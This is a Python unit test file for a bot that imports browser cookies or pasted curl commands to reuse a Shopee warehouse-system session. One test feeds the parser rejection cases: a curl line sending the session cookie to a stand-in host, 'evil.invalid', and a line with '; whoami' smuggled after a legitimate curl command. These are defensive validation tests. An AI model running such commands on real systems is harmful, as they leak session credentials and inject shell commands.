import unittest
from unittest.mock import patch

from dem_bot.wms_manual import parse_session
from dem_bot.direct_wms import DirectWms
from dem_bot import wms_sessions

COOKIE = "wms_user_id=123; wms_user_skey=test-session; wms_setting_whs_v2=VNDB; csrftoken=test-csrf"


class ManualSessionTests(unittest.TestCase):
    def test_cookie_and_curl_import_same_session(self):
        raw = parse_session(COOKIE)
        curl = parse_session(
            "curl 'https://wms.ssc.shopee.vn/api/test' -H 'Cookie: "
            + COOKIE
            + "' -H 'User-Agent: Chrome/test' --compressed"
        )
        self.assertEqual(raw["browser_cookies"], curl["browser_cookies"])
        self.assertEqual(curl["user_agent"], "Chrome/test")
        self.assertEqual(parse_session("Cookie: " + COOKIE), raw)

    def test_copy_as_curl_bash_allows_identical_duplicate_empty_cookie(self):
        copied = (
            "curl --url 'https://wms.ssc.shopee.vn/api/v2/apps/system/user/tob_user_login' "
            "-b 'wms_device_id=; wms_device_id=; " + COOKIE + "' "
            "-H 'user-agent: Chrome/test'"
        )
        parsed = parse_session(copied)
        self.assertEqual(
            sum(cookie["name"] == "wms_device_id" for cookie in parsed["browser_cookies"]), 1
        )
        self.assertEqual(parsed["user_agent"], "Chrome/test")

    def test_rejects_conflicting_duplicate_cookie_values(self):
        with self.assertRaises(ValueError):
            parse_session(COOKIE + "; wms_user_skey=another-session")

    def test_rejects_other_host_shell_and_invalid_cookie_without_echo(self):
        for text in (
            "curl 'https://evil.invalid' -b '" + COOKIE + "'",
            "curl 'https://wms.ssc.shopee.vn' -b '" + COOKIE + "' ; whoami",
            "secret-value",
            COOKIE + "\nsecret-value",
        ):
            with self.subTest(text=text), self.assertRaises(ValueError) as caught:
                parse_session(text)
            self.assertNotIn("secret-value", str(caught.exception))

    def test_import_preserves_shared_transport_for_both_warehouses(self):
        connection = DirectWms("manual-test", lambda: parse_session(COOKIE))
        try:
            with patch.object(wms_sessions, "probe_desktop", return_value={}):
                connection.connect()
                for site in ("VNDB", "VNDL", "VNDB"):
                    with connection.scope(site):
                        child = connection._site_transports[site]
                        self.assertEqual(wms_sessions.cookie_context(child.cookies())[0], site)
                        self.assertEqual(child.session.cookies.get("wms_user_skey"), "test-session")
        finally:
            connection.close()
